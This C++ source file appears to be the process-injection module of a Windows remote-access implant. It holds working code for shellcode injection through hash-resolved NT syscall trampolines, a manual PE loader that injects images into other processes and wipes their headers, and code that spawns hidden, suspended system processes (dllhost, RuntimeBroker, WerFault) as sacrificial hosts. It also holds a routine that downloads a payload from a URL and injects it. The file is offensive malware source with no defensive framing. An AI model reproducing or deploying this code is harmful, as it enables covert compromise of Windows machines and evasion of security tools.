#include "agent.h"

#if __has_include("morph_rt.inc")
#include "morph_rt.inc"
#endif
#ifndef H_NtWriteVirtualMemory
#define H_NtWriteVirtualMemory 0x95F3A792u
#define H_NtAllocateVirtualMemory 0x6793C34Cu
#define H_NtProtectVirtualMemory 0x082962C8u
#define H_NtCreateThreadEx 0xCB0C2130u
#endif

#include <psapi.h>
#include <tlhelp32.h>

#include <cstdint>
#include <cstring>
#include <cwchar>
#include <string>
#include <vector>

#pragma comment(lib, "psapi.lib")

static std::string jerr(const char* op, const char* e) {
    StrOut o;
    o << "{\"ok\":0,\"op\":\"" << op << "\",\"error\":\"" << e << "\"}";
    return o.str();
}

template <typename Fn, typename... Args>
static LONG nt_call(uint32_t hash, Args... args) {
    void* fn = sys_ntdll_fn(hash);
    void* tramp = sys_nt_tramp(fn);
    if (!tramp) {
        return static_cast<LONG>(0xC0000001);
    }
    return reinterpret_cast<Fn>(tramp)(args...);
}

typedef LONG NTSTATUS;
typedef NTSTATUS(NTAPI* NtAllocEx)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* NtWriteEx)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* NtProtectEx)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS(NTAPI* NtCreateThreadEx_t)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
    ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);

static bool remote_write(HANDLE hp, void* dest, const void* src, size_t n) {
    SIZE_T wrote = 0;
    LONG st = nt_call<NtWriteEx>(H_NtWriteVirtualMemory, hp, dest, const_cast<void*>(src), n, &wrote);
    if (st >= 0 && wrote == n) {
        return true;
    }
    return WriteProcessMemory(hp, dest, src, n, &wrote) && wrote == n;
}

static void* remote_alloc(HANDLE hp, size_t n, ULONG prot) {
    PVOID base = nullptr;
    SIZE_T sz = n;
    LONG st = nt_call<NtAllocEx>(H_NtAllocateVirtualMemory, hp, &base, 0, &sz,
        MEM_COMMIT | MEM_RESERVE, prot);
    if (st >= 0 && base) {
        return base;
    }
    return VirtualAllocEx(hp, nullptr, n, MEM_COMMIT | MEM_RESERVE, prot);
}

static bool remote_protect(HANDLE hp, void* p, size_t n, ULONG prot) {
    PVOID base = p;
    SIZE_T sz = n;
    ULONG old = 0;
    LONG st = nt_call<NtProtectEx>(H_NtProtectVirtualMemory, hp, &base, &sz, prot, &old);
    if (st >= 0) {
        return true;
    }
    return VirtualProtectEx(hp, p, n, prot, &old) != 0;
}

static HANDLE remote_thread(HANDLE hp, void* start, void* arg) {
    HANDLE th = nullptr;
    LONG st = nt_call<NtCreateThreadEx_t>(H_NtCreateThreadEx, &th, 0x1FFFFF, nullptr, hp,
        start, arg, 0, 0, 0, 0, nullptr);
    if (st >= 0 && th) {
        return th;
    }
    return CreateRemoteThread(hp, nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(start), arg, 0, nullptr);
}

static HMODULE remote_module(HANDLE hp, const char* dll) {
    HMODULE mods[384] = {};
    DWORD need = 0;
    if (!EnumProcessModulesEx(hp, mods, sizeof(mods), &need, LIST_MODULES_64BIT) &&
        !EnumProcessModules(hp, mods, sizeof(mods), &need)) {
        return nullptr;
    }
    unsigned n = need / sizeof(HMODULE);
    if (n > 384) {
        n = 384;
    }
    char name[MAX_PATH] = {};
    for (unsigned i = 0; i < n; ++i) {
        if (!GetModuleBaseNameA(hp, mods[i], name, MAX_PATH)) {
            continue;
        }
        if (_stricmp(name, dll) == 0) {
            return mods[i];
        }
    }
    return nullptr;
}

static HMODULE remote_load_dll(HANDLE hp, const char* dll) {
    HMODULE already = remote_module(hp, dll);
    if (already) {
        return already;
    }
    wchar_t wpath[MAX_PATH] = {};
    MultiByteToWideChar(CP_ACP, 0, dll, -1, wpath, MAX_PATH);
    size_t bytes = (wcslen(wpath) + 1) * 2;
    void* remote = remote_alloc(hp, bytes, PAGE_READWRITE);
    if (!remote) {
        return nullptr;
    }
    if (!remote_write(hp, remote, wpath, bytes)) {
        return nullptr;
    }
    auto load = GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
    HANDLE th = remote_thread(hp, reinterpret_cast<void*>(load), remote);
    if (!th) {
        return nullptr;
    }
    WaitForSingleObject(th, 15000);
    DWORD code = 0;
    GetExitCodeThread(th, &code);
    CloseHandle(th);
    return remote_module(hp, dll);
}

static bool is_term_api(const char* name) {
    if (!name || !name[0]) {
        return false;
    }
    return _stricmp(name, "ExitProcess") == 0
        || _stricmp(name, "TerminateProcess") == 0
        || _stricmp(name, "RtlExitUserProcess") == 0
        || _stricmp(name, "NtTerminateProcess") == 0;
}

static uint64_t remote_proc(HANDLE hp, const char* dll, const char* name, uint16_t ord, bool byOrd) {
    HMODULE local = GetModuleHandleA(dll);
    if (!local) {
        local = LoadLibraryA(dll);
    }
    if (!local) {
        return 0;
    }
    FARPROC lp = byOrd ? GetProcAddress(local, MAKEINTRESOURCEA(ord)) : GetProcAddress(local, name);
    if (!lp) {
        return 0;
    }
    HMODULE remote = remote_load_dll(hp, dll);
    if (!remote) {
        remote = local;
    }
    return static_cast<uint64_t>(reinterpret_cast<uintptr_t>(lp) - reinterpret_cast<uintptr_t>(local)
        + reinterpret_cast<uintptr_t>(remote));
}

std::string ps_list_json() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return jerr("ps.list", "snapshot");
    }
    PROCESSENTRY32W pe = {};
    pe.dwSize = sizeof(pe);
    StrOut oss;
    oss << "{\"ok\":1,\"op\":\"ps.list\",\"entries\":[";
    bool first = true;
    int n = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (n++ > 400) {
                break;
            }
            std::string name = wide_to_utf8(pe.szExeFile);
            if (!first) {
                oss << ',';
            }
            first = false;
            oss << "{\"pid\":" << pe.th32ProcessID
                << ",\"n\":\"" << json_escape(name) << "\"}";
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    oss << "]}";
    return oss.str();
}

std::string inject_shellcode(unsigned pid, const uint8_t* data, size_t n) {
    if (!pid || !data || n < 1 || n > 8 * 1048576) {
        return jerr("inj.sc", "bad_args");
    }
    HANDLE hp = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hp) {
        return jerr("inj.sc", "open");
    }
    void* mem = remote_alloc(hp, n, PAGE_READWRITE);
    if (!mem || !remote_write(hp, mem, data, n)) {
        CloseHandle(hp);
        return jerr("inj.sc", "write");
    }
    remote_protect(hp, mem, n, PAGE_EXECUTE_READ);
    HANDLE th = remote_thread(hp, mem, nullptr);
    CloseHandle(hp);
    if (!th) {
        return jerr("inj.sc", "thread");
    }
    CloseHandle(th);
    StrOut o;
    o << "{\"ok\":1,\"op\":\"inj.sc\",\"pid\":" << pid << ",\"n\":" << n << "}";
    return o.str();
}

static uint32_t r32(const uint8_t* p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static uint64_t r64(const uint8_t* p) {
    return (uint64_t)r32(p) | ((uint64_t)r32(p + 4) << 32);
}
static void w64(uint8_t* p, uint64_t v) {
    for (int i = 0; i < 8; ++i) {
        p[i] = static_cast<uint8_t>(v >> (8 * i));
    }
}
static void w32(uint8_t* p, uint32_t v) {
    p[0] = (uint8_t)v;
    p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16);
    p[3] = (uint8_t)(v >> 24);
}

std::string map_pe_image(unsigned pid, const uint8_t* raw, size_t rawn) {
    if (!pid || pid == GetCurrentProcessId() || !raw || rawn < 0x200) {
        return jerr("map.pe", "bad_args");
    }
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(raw);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return jerr("map.pe", "not_pe");
    }
    if (static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > rawn) {
        return jerr("map.pe", "trunc");
    }
    auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(raw + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return jerr("map.pe", "need_pe32plus");
    }

    uint32_t imgSize = nt->OptionalHeader.SizeOfImage;
    uint32_t hdrSize = nt->OptionalHeader.SizeOfHeaders;
    uint64_t origBase = nt->OptionalHeader.ImageBase;
    uint32_t entryRva = nt->OptionalHeader.AddressOfEntryPoint;
    bool isDll = (nt->FileHeader.Characteristics & IMAGE_FILE_DLL) != 0;
    if (imgSize < hdrSize || imgSize > 64 * 1048576) {
        return jerr("map.pe", "size");
    }

    std::vector<uint8_t> img(imgSize, 0);
    uint32_t copyHdr = hdrSize;
    if (copyHdr > rawn) {
        copyHdr = static_cast<uint32_t>(rawn);
    }
    std::memcpy(img.data(), raw, copyHdr);

    auto* sec = IMAGE_FIRST_SECTION(const_cast<IMAGE_NT_HEADERS64*>(nt));
    WORD nsec = nt->FileHeader.NumberOfSections;
    for (WORD i = 0; i < nsec; ++i) {
        uint32_t va = sec[i].VirtualAddress;
        uint32_t sz = sec[i].SizeOfRawData;
        uint32_t ptr = sec[i].PointerToRawData;
        if (va >= imgSize) {
            continue;
        }
        if (sz > sec[i].Misc.VirtualSize && sec[i].Misc.VirtualSize) {
            sz = sec[i].Misc.VirtualSize;
        }
        if (va + sz > imgSize) {
            sz = imgSize - va;
        }
        if (ptr + sz > rawn) {
            if (ptr >= rawn) {
                continue;
            }
            sz = static_cast<uint32_t>(rawn - ptr);
        }
        std::memcpy(img.data() + va, raw + ptr, sz);
    }

    agent_heartbeat_tick();
    HANDLE hp = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hp) {
        return jerr("map.pe", "open");
    }
    void* remoteBase = remote_alloc(hp, imgSize, PAGE_READWRITE);
    if (!remoteBase) {
        CloseHandle(hp);
        return jerr("map.pe", "alloc");
    }
    uint64_t newBase = reinterpret_cast<uint64_t>(remoteBase);
    int64_t delta = static_cast<int64_t>(newBase - origBase);

    auto ddRel = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (delta && ddRel.VirtualAddress && ddRel.Size) {
        uint32_t off = ddRel.VirtualAddress;
        uint32_t end = off + ddRel.Size;
        if (end > imgSize) {
            end = imgSize;
        }
        while (off + 8 <= end) {
            uint32_t va = r32(img.data() + off);
            uint32_t block = r32(img.data() + off + 4);
            if (block < 8) {
                break;
            }
            uint32_t entries = (block - 8) / 2;
            uint32_t p = off + 8;
            for (uint32_t e = 0; e < entries && p + 2 <= end; ++e) {
                uint16_t ent = static_cast<uint16_t>(img[p] | (img[p + 1] << 8));
                p += 2;
                uint16_t typ = ent >> 12;
                uint32_t rel = va + (ent & 0xFFF);
                if (typ == 10 && rel + 8 <= imgSize) {
                    w64(img.data() + rel, static_cast<uint64_t>(static_cast<int64_t>(r64(img.data() + rel)) + delta));
                } else if (typ == 3 && rel + 4 <= imgSize) {
                    w32(img.data() + rel, static_cast<uint32_t>(static_cast<int32_t>(r32(img.data() + rel)) + static_cast<int32_t>(delta)));
                }
            }
            off += block;
        }
    }

    auto ddImp = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (ddImp.VirtualAddress && ddImp.Size) {
        uint32_t off = ddImp.VirtualAddress;
        while (off + 20 <= imgSize) {
            uint32_t orig = r32(img.data() + off);
            uint32_t nameRva = r32(img.data() + off + 12);
            uint32_t first = r32(img.data() + off + 16);
            if (!orig && !nameRva && !first) {
                break;
            }
            const char* dll = nameRva < imgSize ? reinterpret_cast<const char*>(img.data() + nameRva) : "";
            uint32_t thunk = orig ? orig : first;
            uint32_t iat = first;
            while (thunk + 8 <= imgSize && iat + 8 <= imgSize) {
                uint64_t entry = r64(img.data() + thunk);
                if (!entry) {
                    break;
                }
                uint64_t resolved = 0;
                if (entry & 0x8000000000000000ull) {
                    resolved = remote_proc(hp, dll, nullptr, static_cast<uint16_t>(entry & 0xFFFF), true);
                } else {
                    uint32_t hint = static_cast<uint32_t>(entry) + 2;
                    const char* fn = hint < imgSize ? reinterpret_cast<const char*>(img.data() + hint) : "";
                    if (is_term_api(fn)) {
                        resolved = remote_proc(hp, "kernel32.dll", "ExitThread", 0, false);
                    } else {
                        resolved = remote_proc(hp, dll, fn, 0, false);
                    }
                }
                if (!resolved) {
                    CloseHandle(hp);
                    return jerr("map.pe", "iat");
                }
                w64(img.data() + iat, resolved);
                thunk += 8;
                iat += 8;
            }
            off += 20;
        }
    }

    if (!remote_write(hp, remoteBase, img.data(), imgSize)) {
        CloseHandle(hp);
        return jerr("map.pe", "write");
    }
    uint32_t wipe = hdrSize;
    if (nsec && sec[0].VirtualAddress && sec[0].VirtualAddress < wipe) {
        wipe = sec[0].VirtualAddress;
    }
    if (wipe > 16) {
        std::vector<uint8_t> z(wipe, 0);
        remote_write(hp, remoteBase, z.data(), wipe);
    }

    for (WORD i = 0; i < nsec; ++i) {
        DWORD ch = sec[i].Characteristics;
        ULONG prot = PAGE_READONLY;
        bool x = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;
        bool w = (ch & IMAGE_SCN_MEM_WRITE) != 0;
        bool r = (ch & IMAGE_SCN_MEM_READ) != 0;
        if (x && w) {
            prot = PAGE_EXECUTE_READ;
        } else if (x) {
            prot = PAGE_EXECUTE_READ;
        } else if (w) {
            prot = PAGE_READWRITE;
        } else if (r) {
            prot = PAGE_READONLY;
        }
        uint32_t vsz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (vsz) {
            remote_protect(hp, reinterpret_cast<uint8_t*>(remoteBase) + sec[i].VirtualAddress, vsz, prot);
        }
    }

    void* start = reinterpret_cast<uint8_t*>(remoteBase) + entryRva;
    void* arg = isDll ? remoteBase : nullptr;
    if (isDll) {
        uint8_t stub[32] = {
            0x48, 0xB9, 0,0,0,0,0,0,0,0,
            0x48, 0xC7, 0xC2, 0x01, 0x00, 0x00, 0x00,
            0x4D, 0x31, 0xC0,
            0x48, 0xB8, 0,0,0,0,0,0,0,0,
            0xFF, 0xE0
        };
        w64(stub + 2, newBase);
        w64(stub + 22, newBase + entryRva);
        void* rstub = remote_alloc(hp, sizeof(stub), PAGE_READWRITE);
        if (!rstub || !remote_write(hp, rstub, stub, sizeof(stub))) {
            CloseHandle(hp);
            return jerr("map.pe", "stub");
        }
        remote_protect(hp, rstub, sizeof(stub), PAGE_EXECUTE_READ);
        start = rstub;
        arg = nullptr;
    }
    agent_heartbeat_tick();
    HANDLE th = remote_thread(hp, start, arg);
    CloseHandle(hp);
    if (!th) {
        return jerr("map.pe", "thread");
    }
    CloseHandle(th);
    char base[32];
    std::snprintf(base, sizeof(base), "0x%llx", static_cast<unsigned long long>(newBase));
    StrOut o;
    o << "{\"ok\":1,\"op\":\"map.pe\",\"pid\":" << pid << ",\"base\":\"" << base << "\"}";
    return o.str();
}

static DWORD spawn_sacrificial_host() {
    const wchar_t* hosts[] = {
        L"C:\\Windows\\System32\\dllhost.exe",
        L"C:\\Windows\\System32\\RuntimeBroker.exe",
        L"C:\\Windows\\System32\\WerFault.exe",
        L"C:\\Windows\\System32\\notepad.exe",
    };
    const DWORD base = CREATE_SUSPENDED | CREATE_NO_WINDOW | DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP;
    for (const wchar_t* host : hosts) {
        STARTUPINFOW si = {};
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi = {};
        BOOL ok = CreateProcessW(host, nullptr, nullptr, nullptr, FALSE,
            base | CREATE_BREAKAWAY_FROM_JOB, nullptr, nullptr, &si, &pi);
        if (!ok) {
            ok = CreateProcessW(host, nullptr, nullptr, nullptr, FALSE,
                base, nullptr, nullptr, &si, &pi);
        }
        if (!ok) {
            continue;
        }
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        if (pi.dwProcessId && pi.dwProcessId != GetCurrentProcessId()) {
            return pi.dwProcessId;
        }
    }
    return 0;
}

DWORD agent_host_pid() {
    // Never explorer/self: a mapped EXE CRT calls ExitProcess and takes the host with it.
    return spawn_sacrificial_host();
}

void agent_detach_shell() {
    static LONG once = 0;
    if (InterlockedCompareExchange(&once, 1, 0) != 0) {
        return;
    }
    const DWORD self = GetCurrentProcessId();
    DWORD parent = 0;
    wchar_t parentName[MAX_PATH] = {};
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return;
    }
    PROCESSENTRY32W pe = {};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == self) {
                parent = pe.th32ParentProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
        if (parent) {
            pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe)) {
                do {
                    if (pe.th32ProcessID == parent) {
                        wcsncpy(parentName, pe.szExeFile, MAX_PATH - 1);
                        parentName[MAX_PATH - 1] = 0;
                        break;
                    }
                } while (Process32NextW(snap, &pe));
            }
        }
    }
    CloseHandle(snap);
    if (parentName[0] == 0 || _wcsicmp(parentName, L"explorer.exe") != 0) {
        return;
    }
    wchar_t path[32768] = {};
    DWORD n = GetModuleFileNameW(nullptr, path, 32768);
    if (n == 0 || n >= 32768) {
        return;
    }
    std::wstring cmd = GetCommandLineW() ? GetCommandLineW() : path;
    std::vector<wchar_t> buf(cmd.begin(), cmd.end());
    buf.push_back(L'\0');
    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    const DWORD flags = CREATE_NO_WINDOW | DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP;
    BOOL ok = CreateProcessW(path, buf.data(), nullptr, nullptr, FALSE,
        flags | CREATE_BREAKAWAY_FROM_JOB, nullptr, nullptr, &si, &pi);
    if (!ok) {
        ok = CreateProcessW(path, buf.data(), nullptr, nullptr, FALSE,
            flags, nullptr, nullptr, &si, &pi);
    }
    if (!ok) {
        return;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    ExitProcess(0);
}

std::string inject_from_url(const std::string& op, unsigned pid, const std::string& url) {
    if (url.empty() || pid == 0) {
        return jerr(op.c_str(), "bad_args");
    }
    std::string bin;
    if (!http_get_bin(utf8_to_wide(url), bin)) {
        return jerr(op.c_str(), "download");
    }
    auto* p = reinterpret_cast<const uint8_t*>(bin.data());
    if (op == "map.pe") {
        return map_pe_image(pid, p, bin.size());
    }
    return inject_shellcode(pid, p, bin.size());
}
